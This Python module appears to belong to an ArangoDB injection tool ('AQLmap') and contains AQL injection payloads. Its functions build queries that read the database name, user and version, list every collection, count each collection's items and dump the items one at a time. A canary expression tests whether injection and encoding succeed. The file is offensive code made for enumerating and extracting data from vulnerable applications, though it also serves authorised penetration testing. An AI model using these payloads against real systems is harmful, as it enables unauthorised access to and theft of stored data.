"""AQL injection payloads for database enumeration and exploitation.

Payloads contain generic AQL queries without extraction method specifics.
The extraction method (error-based via FAIL, reflected, time-based, etc.)
is applied by the engine, not by the payloads themselves.
"""

from typing import Dict


def get_db_info_payloads() -> Dict[str, str]:
    """Generate all metadata extraction payloads.
    
    Returns:
        dict: Mapping of metadata type to AQL query
    """
    return {
        "database": "CURRENT_DATABASE()",
        "username": "CURRENT_USER()",
        "version": "VERSION()",
    }


def get_collection_names_payload() -> str:
    """Get AQL payload to retrieve all collection names.
    
    Returns a CONCAT_SEPARATOR expression that joins all collection names
    with "/" as separator. Since ArangoDB collection names cannot contain "/",
    this allows splitting the result back into individual names.
    
    Returns:
        str: AQL expression that returns concatenated collection names
    """
    return "CONCAT_SEPARATOR('/', FOR c IN COLLECTIONS() RETURN c.name)"


def get_collection_items_count_payload(collection_name) -> str:
    """Get AQL payload to count items in a collection.
    
    Args:
        collection_name: Name of the collection to count
        
    Returns:
        str: AQL expression that returns the number of items (uses backticks for escaping)
    """
    return f"LENGTH(`{collection_name}`)"


def get_item_from_collection_payload(collection_name, item_position_by_id) -> str:
    """Get AQL payload to retrieve a specific item from a collection.
    
    Retrieves a single item at the specified position when sorted by _id.
    Uses LIMIT with offset to select the specific item.
    
    Args:
        collection_name: Name of the collection
        item_position_by_id: 0-based position of the item (after sorting by _id)
        
    Returns:
        str: AQL expression that returns the item as a string (backticks for escaping)
    """
    return f"FOR i IN `{collection_name}` SORT i._id LIMIT {item_position_by_id},1 RETURN TO_STRING(i)"


def get_canary_test_payload() -> str:
    """Get canary test payload for injection and encoding validation.
    
    Returns a simple expression that evaluates to the canary string.
    """
    return "CONCAT('{', REVERSE('pamLQA'), ' \"canary\" & test}')"


def get_expected_canary_string() -> str:
    """Get the expected evaluation for the canary test payload.
    
    Returns the canary string.
    """
    return "{AQLmap \"canary\" & test}"
